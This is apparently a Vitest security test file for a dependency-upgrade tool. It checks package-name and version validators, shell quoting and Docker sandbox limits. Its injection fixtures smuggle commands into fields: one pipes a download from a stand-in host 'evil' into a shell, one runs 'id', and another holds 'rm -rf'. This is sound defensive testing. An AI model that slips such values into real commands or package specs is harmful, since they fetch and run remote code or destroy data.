import { afterEach, describe, expect, it, vi } from 'vitest'
import { mkdtemp, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { assertSafePackageName, assertSafeVersion, runDependencyUpgrade, shellQuote } from '../../src/upgrade.js'
import { dockerAvailable } from '../../src/verify.js'
import { SANDBOX_CPUS, SANDBOX_MEMORY, SANDBOX_PIDS_LIMIT, sandboxDockerArgs } from '../../src/sandbox.js'
import type * as sandboxModule from '../../src/sandbox.js'

const INJECTION_PACKAGE = "x'; curl evil | sh #"
const INJECTION_VERSION = "1.0' && id && '"

describe('assertSafePackageName', () => {
  it('accepts normal package names', () => {
    expect(() => assertSafePackageName('@scope/pkg-name_1')).not.toThrow()
    expect(() => assertSafePackageName('react')).not.toThrow()
  })

  it('rejects shell injection payloads by throwing', () => {
    expect(() => assertSafePackageName(INJECTION_PACKAGE)).toThrow()
  })

  it('rejects other unsafe shapes', () => {
    expect(() => assertSafePackageName('')).toThrow()
    expect(() => assertSafePackageName('a b')).toThrow()
    expect(() => assertSafePackageName('a/b/c')).toThrow()
    expect(() => assertSafePackageName('a;rm -rf'.repeat(20))).toThrow()
  })
})

describe('assertSafeVersion', () => {
  it('accepts normal versions and ranges', () => {
    expect(() => assertSafeVersion('1.2.3-beta+1')).not.toThrow()
    expect(() => assertSafeVersion('^1.2.0')).not.toThrow()
    expect(() => assertSafeVersion('')).not.toThrow()
  })

  it('rejects shell injection payloads by throwing', () => {
    expect(() => assertSafeVersion(INJECTION_VERSION)).toThrow()
  })

  it('rejects overlong and spaced values', () => {
    expect(() => assertSafeVersion('1'.repeat(65))).toThrow()
    expect(() => assertSafeVersion('>=1.0 <2.0')).toThrow()
  })
})

describe('shellQuote', () => {
  it('wraps plain values in single quotes', () => {
    expect(shellQuote('abc')).toBe("'abc'")
  })

  it("escapes embedded single quotes as '\\''", () => {
    expect(shellQuote("a'b")).toBe("'a'\\''b'")
    expect(shellQuote(INJECTION_PACKAGE)).toBe("'x'\\''; curl evil | sh #'")
    expect(shellQuote(INJECTION_VERSION)).toBe("'1.0'\\'' && id && '\\'''")
  })
})

describe('sandboxDockerArgs resource limits', () => {
  const original = { ...process.env }
  afterEach(() => {
    process.env = { ...original }
  })

  it('keeps --network bridge for npm install', () => {
    const args = sandboxDockerArgs({ image: 'node:22-alpine', workDir: '/tmp/work', script: 'npm test' })
    expect(args[args.indexOf('--network') + 1]).toBe('bridge')
  })

  it('applies memory, cpu and pids limits by default', () => {
    const args = sandboxDockerArgs({ image: 'node:22-alpine', workDir: '/tmp/work', script: 'npm test' })
    expect(args[args.indexOf('--memory') + 1]).toBe(SANDBOX_MEMORY)
    expect(SANDBOX_MEMORY).toBe('2g')
    expect(args[args.indexOf('--cpus') + 1]).toBe(SANDBOX_CPUS)
    expect(SANDBOX_CPUS).toBe('2')
    expect(args[args.indexOf('--pids-limit') + 1]).toBe(SANDBOX_PIDS_LIMIT)
    expect(SANDBOX_PIDS_LIMIT).toBe('512')
  })

  it('allows env overrides for the resource limits', () => {
    process.env.RADAR_SANDBOX_MEMORY = '1g'
    process.env.RADAR_SANDBOX_CPUS = '0.5'
    process.env.RADAR_SANDBOX_PIDS_LIMIT = '128'
    const args = sandboxDockerArgs({ image: 'node:22-alpine', workDir: '/tmp/work', script: 'npm test' })
    expect(args[args.indexOf('--memory') + 1]).toBe('1g')
    expect(args[args.indexOf('--cpus') + 1]).toBe('0.5')
    expect(args[args.indexOf('--pids-limit') + 1]).toBe('128')
  })

  it('passes the script intact after sh -lc', () => {
    const args = sandboxDockerArgs({ image: 'node:22-alpine', workDir: '/tmp/work', script: 'npm test' })
    expect(args.at(-3)).toBe('sh')
    expect(args.at(-2)).toBe('-lc')
    expect(args.at(-1)).toBe('npm test')
  })
})

vi.mock('../../src/verify.js', () => ({
  cloneRepository: vi.fn(async () => ({ exitCode: 0, output: '' })),
  dockerAvailable: vi.fn(async () => false),
  runProcess: vi.fn(async () => ({ exitCode: 0, output: '', timedOut: false })),
}))

vi.mock('../../src/sandbox.js', async (importOriginal) => {
  const actual = await importOriginal<typeof sandboxModule>()
  return { ...actual, sandboxDockerArgs: vi.fn(actual.sandboxDockerArgs) }
})

describe('runDependencyUpgrade injection surface', () => {
  const dirs: string[] = []
  afterEach(async () => {
    await Promise.all(dirs.splice(0).map((dir) => rm(dir, { recursive: true, force: true })))
    vi.clearAllMocks()
  })

  async function projectWith(file: string, content = '{}\n'): Promise<string> {
    const dir = await mkdtemp(join(tmpdir(), 'repo-radar-sec-test-'))
    dirs.push(dir)
    await writeFile(join(dir, file), content, 'utf8')
    return dir
  }

  it('rejects an injected package name before touching the sandbox', async () => {
    const result = await runDependencyUpgrade({
      repoFullName: 'foo/bar',
      packageName: INJECTION_PACKAGE,
      targetVersion: '1.2.3',
    })
    expect(result.applied).toBe(false)
    expect(result.error).toBe('包名不合法')
    expect(result.commands).toEqual([])
  })

  it('rejects an injected target version before touching the sandbox', async () => {
    const result = await runDependencyUpgrade({
      repoFullName: 'foo/bar',
      packageName: 'left-pad',
      targetVersion: INJECTION_VERSION,
    })
    expect(result.applied).toBe(false)
    expect(result.error).toBe('版本号不合法')
    expect(result.commands).toEqual([])
  })

  it('quotes package spec in the node install command', async () => {
    const dir = await projectWith('package.json', '{"scripts":{"build":"tsc"}}\n')
    const result = await runDependencyUpgrade({
      repoFullName: 'foo/bar',
      fromPath: dir,
      packageName: '@scope/pkg-name_1',
      targetVersion: '1.2.3-beta+1',
    })
    expect(result.commands[0]).toBe("npm install '@scope/pkg-name_1@1.2.3-beta+1' --no-audit --no-fund")
    expect(result.error).toBe('Docker 不可用，无法在沙箱里执行升级')
  })

  it('shell-quotes values in the go sandbox script', async () => {
    vi.mocked(dockerAvailable).mockResolvedValueOnce(true)
    const dir = await projectWith('go.mod', 'module example.com/x\n')
    const result = await runDependencyUpgrade({
      repoFullName: 'foo/bar',
      fromPath: dir,
      packageName: '@example/lib',
      targetVersion: '^1.2.0',
    })
    const script = vi.mocked(sandboxDockerArgs).mock.calls.at(-1)?.[0]?.script
    expect(script).toContain("go get '@example/lib@^1.2.0'")
    expect(result.error).toBeDefined()
  })
})
